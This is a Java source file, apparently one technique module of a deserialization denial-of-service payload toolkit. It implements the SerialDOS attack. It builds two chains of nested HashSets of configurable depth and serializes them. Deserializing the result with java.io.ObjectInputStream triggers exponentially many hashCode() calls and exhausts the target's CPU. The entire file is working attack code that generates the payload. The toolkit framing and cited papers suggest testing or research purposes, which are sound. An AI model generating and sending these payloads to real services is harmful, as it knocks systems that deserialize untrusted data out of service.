package dsdos;

import java.io.ByteArrayOutputStream;
import java.io.ObjectOutputStream;
import java.util.Collections;
import java.util.HashSet;
import java.util.List;
import java.util.Map;
import java.util.Set;

/**
 * SerialDOS (Wouter Coekaerts, 2015) for java.io.ObjectInputStream.
 *
 * Builds two chains of HashSets in which every set at level k contains both sets of
 * level k+1 (Dietrich et al., ECOOP 2017, Listing 2). Deserializing the root rebuilds
 * every HashSet, and HashSet.hashCode() recurses into its elements, so the number of
 * hashCode() invocations grows as 5 * 2^(depth-1) - 2 while the payload grows linearly.
 */
final class SerialDos implements Technique {
    @Override
    public String id() {
        return "java/jdk/serialdos";
    }

    @Override
    public String summary() {
        return "Nested HashSets whose hashCode() call tree grows exponentially with depth (CPU)";
    }

    @Override
    public String doc() {
        return "docs/techniques/serialdos/java.md";
    }

    @Override
    public List<Param> params() {
        return Collections.singletonList(new Param(
                "depth", "integer", 100, 1, 10000,
                "Number of levels of the two HashSet chains"));
    }

    @Override
    @SuppressWarnings({"rawtypes", "unchecked"})
    public byte[] generate(Map<String, Long> params) throws Exception {
        long depth = params.get("depth");
        Set root = new HashSet();
        Set s1 = root;
        Set s2 = new HashSet();
        for (long i = 0; i < depth; i++) {
            Set t1 = new HashSet();
            Set t2 = new HashSet();
            // Makes t1 and t2 unequal, so that both are kept as elements of s1 and s2.
            t1.add("foo");
            s1.add(t1);
            s1.add(t2);
            s2.add(t1);
            s2.add(t2);
            s1 = t1;
            s2 = t2;
        }
        ByteArrayOutputStream bytes = new ByteArrayOutputStream();
        ObjectOutputStream out = new ObjectOutputStream(bytes);
        out.writeObject(root);
        out.close();
        return bytes.toByteArray();
    }
}
